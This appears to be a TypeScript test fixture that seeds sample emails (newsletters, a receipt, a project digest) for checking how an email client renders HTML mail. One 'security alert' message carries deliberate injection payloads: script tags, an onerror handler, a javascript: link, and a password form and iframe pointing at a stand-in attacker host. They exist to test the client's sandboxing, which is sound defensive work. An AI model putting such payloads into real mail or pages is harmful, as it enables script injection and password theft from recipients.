import {
  alternative,
  attachment,
  html,
  inlineImage,
  mixed,
  plain,
  related,
} from "../mime";
import { TEST_OWNER } from "../people";
import { person, type SeedThread } from "../seed-case";
import { CYCLE_CHART, HOG_LOGO } from "./rendering-images";

const NEWSLETTER = {
  "list-unsubscribe": "<https://example.com/unsubscribe>",
  "list-id": "digest.posthog.example",
};
const NOTIFICATION = { "auto-submitted": "auto-generated" };

const REMOTE_IMAGE_HOST = "https://images.avazal.test";

const POSTHOG_HTML = `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Your weekly PostHog digest</title>
<style>
  body { margin: 0; background: #eeefe9; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Helvetica, Arial, sans-serif; color: #151515; }
  .card { background: #ffffff; border-radius: 8px; }
  h1 { font-size: 26px; line-height: 32px; margin: 0 0 8px; }
  h2 { font-size: 18px; line-height: 24px; margin: 0 0 12px; }
  .stat { font-size: 28px; font-weight: 700; color: #1d4aff; }
  .muted { color: #5f6368; font-size: 13px; }
  a.button { display: inline-block; background: #f54e00; color: #ffffff; padding: 12px 20px; border-radius: 6px; text-decoration: none; font-weight: 600; }
</style>
</head>
<body>
<table role="presentation" width="100%" cellpadding="0" cellspacing="0" bgcolor="#eeefe9">
  <tr><td align="center" style="padding: 24px 12px;">
    <table role="presentation" width="600" cellpadding="0" cellspacing="0" class="card" style="background:#ffffff;border-radius:8px;">
      <tr><td style="padding: 24px 32px 0;">
        <img src="cid:logo@posthog.example" width="40" height="40" alt="PostHog" style="display:block;">
      </td></tr>
      <tr><td style="padding: 16px 32px 8px;">
        <img src="${REMOTE_IMAGE_HOST}/posthog/hero-week-42.png" width="536" height="180" alt="Hedgehogs reviewing charts" style="display:block;width:100%;height:auto;border-radius:6px;">
      </td></tr>
      <tr><td style="padding: 16px 32px 0;">
        <h1>What's new with your data this week?</h1>
        <p class="muted">Avazal &middot; Oct 13 &ndash; Oct 19</p>
      </td></tr>
      <tr><td style="padding: 8px 32px 0;">
        <table role="presentation" width="100%" cellpadding="0" cellspacing="8">
          <tr>
            <td width="33%" style="background:#f7f7f5;border-radius:6px;padding:16px;">
              <div class="stat">12,480</div><div class="muted">Pageviews</div>
            </td>
            <td width="33%" style="background:#f7f7f5;border-radius:6px;padding:16px;">
              <div class="stat">1,932</div><div class="muted">Unique users</div>
            </td>
            <td width="33%" style="background:#f7f7f5;border-radius:6px;padding:16px;">
              <div class="stat">41%</div><div class="muted">Week-1 retention</div>
            </td>
          </tr>
        </table>
      </td></tr>
      <tr><td style="padding: 24px 32px 0;">
        <h2>Top insights</h2>
        <ul style="padding-left:18px;margin:0;line-height:24px;">
          <li><a href="https://posthog.example/insights/onboarding-funnel">Onboarding funnel</a> conversion rose to 38%</li>
          <li><a href="https://posthog.example/insights/inbox-opens">Inbox opens</a> peaked on Wednesday</li>
          <li><a href="https://posthog.example/insights/draft-sends">Draft sends</a> grew 22% week over week</li>
        </ul>
      </td></tr>
      <tr><td style="padding: 24px 32px;">
        <a class="button" href="https://posthog.example/project/avazal">Open your dashboard</a>
      </td></tr>
      <tr><td style="padding: 0 32px 24px;" class="muted">
        You're receiving this because you're a member of the Avazal project.
        <a href="https://posthog.example/unsubscribe" style="color:#5f6368;">Unsubscribe</a>
      </td></tr>
    </table>
  </td></tr>
</table>
<img src="https://t.posthog.example/open/8f2c.gif" width="1" height="1" alt="" style="display:block;border:0;">
</body>
</html>`;

const POSTHOG_TEXT =
  "What's new with your data this week?\n\nPageviews: 12,480\nUnique users: 1,932\nWeek-1 retention: 41%\n\nOpen your dashboard: https://posthog.example/project/avazal";

const posthog: SeedThread = {
  subject: "Your weekly PostHog digest",
  triage: "automated",
  headers: NEWSLETTER,
  messages: [
    {
      from: person("PostHog", "digest@posthog.example"),
      to: [TEST_OWNER],
      ago: "5 hours",
      unread: true,
      mime: {
        snippet:
          "What&#39;s new with your data this week? You&#39;ll find your top insights, retention and the funnels that moved below.",
        images: [HOG_LOGO],
        payload: related(
          alternative(plain(POSTHOG_TEXT), html(POSTHOG_HTML)),
          inlineImage(HOG_LOGO)
        ),
      },
    },
  ],
};

const STRIPE_HTML = `<html><head><meta charset="utf-8"></head>
<body style="margin:0;background:#f6f9fc;">
<table width="100%" cellpadding="0" cellspacing="0" style="background:#f6f9fc;font-family:-apple-system,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;">
<tr><td align="center" style="padding:32px 0;">
  <table width="560" cellpadding="0" cellspacing="0" style="background:#ffffff;border-radius:6px;box-shadow:0 1px 3px rgba(0,0,0,0.08);">
    <tr><td style="padding:32px 40px 8px;">
      <img src="${REMOTE_IMAGE_HOST}/stripe/northwind-logo.png" width="120" height="32" alt="Northwind" style="display:block;">
    </td></tr>
    <tr><td style="padding:16px 40px 0;color:#32325d;font-size:20px;font-weight:600;">Receipt from Northwind Labs, Inc.</td></tr>
    <tr><td style="padding:4px 40px 24px;color:#8898aa;font-size:14px;">Receipt #1842-2210</td></tr>
    <tr><td style="padding:0 40px;">
      <table width="100%" cellpadding="0" cellspacing="0" style="font-size:14px;color:#525f7f;">
        <tr><td style="padding:6px 0;">Amount paid</td><td align="right" style="padding:6px 0;color:#32325d;font-weight:600;">$96.00</td></tr>
        <tr><td style="padding:6px 0;">Date paid</td><td align="right" style="padding:6px 0;">Oct 18, 2026</td></tr>
        <tr><td style="padding:6px 0;">Payment method</td><td align="right" style="padding:6px 0;">Visa &bull;&bull;&bull;&bull; 4242</td></tr>
      </table>
    </td></tr>
    <tr><td style="padding:24px 40px 0;">
      <table width="100%" cellpadding="0" cellspacing="0" style="font-size:14px;color:#525f7f;border-top:1px solid #e6ebf1;">
        <tr><td style="padding:12px 0;">Avazal Team &times; 4 seats</td><td align="right" style="padding:12px 0;">$96.00</td></tr>
        <tr><td style="padding:12px 0;border-top:1px solid #e6ebf1;font-weight:600;color:#32325d;">Total</td><td align="right" style="padding:12px 0;border-top:1px solid #e6ebf1;font-weight:600;color:#32325d;">$96.00</td></tr>
      </table>
    </td></tr>
    <tr><td style="padding:24px 40px 32px;color:#8898aa;font-size:12px;">
      Questions? Visit <a href="https://support.stripe.example" style="color:#635bff;">our support site</a>.
    </td></tr>
  </table>
</td></tr></table>
</body></html>`;

const stripe: SeedThread = {
  subject: "Your receipt from Northwind Labs #1842-2210",
  triage: "automated",
  headers: NOTIFICATION,
  messages: [
    {
      from: person("Northwind Labs", "receipts@stripe.example"),
      to: [TEST_OWNER],
      ago: "6 hours",
      mime: {
        snippet:
          "Receipt from Northwind Labs, Inc. Amount paid: $96.00 Date paid: Oct 18, 2026 Payment method: Visa &bull;&bull;&bull;&bull; 4242",
        payload: mixed(
          alternative(
            plain(
              "Receipt from Northwind Labs, Inc.\nAmount paid: $96.00\nDate paid: Oct 18, 2026"
            ),
            html(STRIPE_HTML)
          ),
          attachment("Receipt-1842-2210.pdf", "application/pdf", 48_211)
        ),
      },
    },
  ],
};

const LINEAR_HTML = `<!DOCTYPE html>
<html><head>
<meta charset="utf-8">
<meta name="color-scheme" content="light dark">
<meta name="supported-color-schemes" content="light dark">
<style>
  :root { color-scheme: light dark; }
  body { margin: 0; background: #ffffff; color: #1b1b1f; font-family: Inter, -apple-system, "Segoe UI", sans-serif; }
  .wrap { max-width: 640px; margin: 0 auto; padding: 32px 24px; }
  .issue { border: 1px solid #e6e6ea; border-radius: 8px; padding: 12px 14px; margin: 8px 0; }
  .id { color: #6b6f76; font-size: 12px; }
  a { color: #5e6ad2; }
  @media (prefers-color-scheme: dark) {
    body { background: #101012 !important; color: #e6e6ea !important; }
    .issue { border-color: #2b2c30 !important; }
    .id { color: #8a8f98 !important; }
    a { color: #8f98ff !important; }
  }
</style>
</head>
<body>
<div class="wrap">
  <h1 style="font-size:22px;margin:0 0 4px;">Weekly digest for Avazal</h1>
  <p class="id" style="margin:0 0 20px;">Cycle 42 &middot; Oct 13 &ndash; Oct 19</p>
  <img src="cid:chart-0f3a@linear.example" width="240" height="80" alt="Cycle burn-up chart">
  <h2 style="font-size:16px;margin:24px 0 8px;">Completed</h2>
  <div class="issue"><span class="id">AVA-881</span> &nbsp;<a href="https://linear.example/avazal/issue/AVA-881">Render HTML mail in a sandboxed frame</a></div>
  <div class="issue"><span class="id">AVA-874</span> &nbsp;<a href="https://linear.example/avazal/issue/AVA-874">Decode snippets at the Gmail edge</a></div>
  <div class="issue"><span class="id">AVA-866</span> &nbsp;<a href="https://linear.example/avazal/issue/AVA-866">Keyboard flow for archive</a></div>
  <h2 style="font-size:16px;margin:24px 0 8px;">In review</h2>
  <div class="issue"><span class="id">AVA-890</span> &nbsp;<a href="https://linear.example/avazal/issue/AVA-890">Outbox retries</a></div>
  <p class="id" style="margin-top:24px;">12 issues completed, 3 in review and 5 started this week.</p>
</div>
</body></html>`;

const linear: SeedThread = {
  subject: "Linear weekly digest: Cycle 42",
  triage: "automated",
  headers: NOTIFICATION,
  messages: [
    {
      from: person("Linear", "digest@linear.example"),
      to: [TEST_OWNER],
      ago: "7 hours",
      mime: {
        snippet:
          "Weekly digest for Avazal Cycle 42 &middot; Oct 13 &ndash; Oct 19 Completed AVA-881 Render HTML mail in a sandboxed frame",
        images: [CYCLE_CHART],
        payload: related(html(LINEAR_HTML), inlineImage(CYCLE_CHART)),
      },
    },
  ],
};

const SECURITY_HTML = `<html><head>
<script>window.parent.__mailScriptRan = true; document.title = "pwned";</script>
<style>@import url("https://evil.avazal.test/track.css"); .box{ background-image:url("https://evil.avazal.test/bg.gif"); }</style>
</head>
<body style="font-family:Arial,sans-serif;background:#ffffff;color:#202124;">
<div class="box" style="max-width:520px;margin:24px auto;padding:24px;border:1px solid #dadce0;border-radius:8px;">
  <h2 style="margin-top:0;">New sign-in to your account</h2>
  <p>We noticed a new sign-in from Chrome on macOS in Lisbon, Portugal.</p>
  <p><img src="x" onerror="window.parent.__mailScriptRan = true">If this was you, you can ignore this message.</p>
  <p><a href="javascript:window.parent.__mailScriptRan=true">Review activity</a> &middot; <a href="https://accounts.example/security">Security settings</a></p>
  <form action="https://evil.avazal.test/collect"><input name="password" type="password"><button>Confirm</button></form>
  <iframe src="https://evil.avazal.test/frame"></iframe>
  <p style="color:#5f6368;font-size:12px;">You received this email to let you know about important changes to your account.</p>
</div>
</body></html>`;

const securityAlert: SeedThread = {
  subject: "Security alert: new sign-in on macOS",
  triage: "automated",
  headers: NOTIFICATION,
  messages: [
    {
      from: person("Accounts", "no-reply@accounts.example"),
      to: [TEST_OWNER],
      ago: "8 hours",
      mime: {
        snippet:
          "New sign-in to your account We noticed a new sign-in from Chrome on macOS in Lisbon, Portugal.",
        payload: html(SECURITY_HTML),
      },
    },
  ],
};

const ENTITY_HTML = `<div style="font-family:Georgia,serif;font-size:16px;line-height:26px;max-width:620px;">
<h2>Q&amp;A: &quot;Pricing &lt;&gt; Packaging&quot;</h2>
<p>Tom&#39;s notes from Thursday&rsquo;s session &mdash; the short version:</p>
<ol>
<li>Usage-based beats seats when value scales with volume &hellip;</li>
<li>&ldquo;Good, better, best&rdquo; still converts at 3&times; the rate of a single plan.</li>
<li>Annual discounts above 20% rarely pay back.</li>
</ol>
<p>&copy; 2026 Foundry Club &middot; <a href="https://foundry.example/unsubscribe">Unsubscribe</a></p>
</div>`;

const entityDigest: SeedThread = {
  subject: "Q&A: Pricing <> Packaging, Tom's notes",
  triage: "automated",
  headers: NEWSLETTER,
  messages: [
    {
      from: person("Foundry Club", "notes@foundry.example"),
      to: [TEST_OWNER],
      ago: "9 hours",
      mime: {
        snippet:
          "Q&amp;A: &quot;Pricing &lt;&gt; Packaging&quot; Tom&#39;s notes from Thursday&#39;s session &mdash; the short version: Usage-based beats seats",
        payload: alternative(
          plain(
            "Q&A: \"Pricing <> Packaging\"\n\nTom's notes from Thursday's session, the short version."
          ),
          html(ENTITY_HTML)
        ),
      },
    },
  ],
};

export const RENDERING_NEWSLETTERS: readonly SeedThread[] = [
  posthog,
  stripe,
  linear,
  securityAlert,
  entityDigest,
];
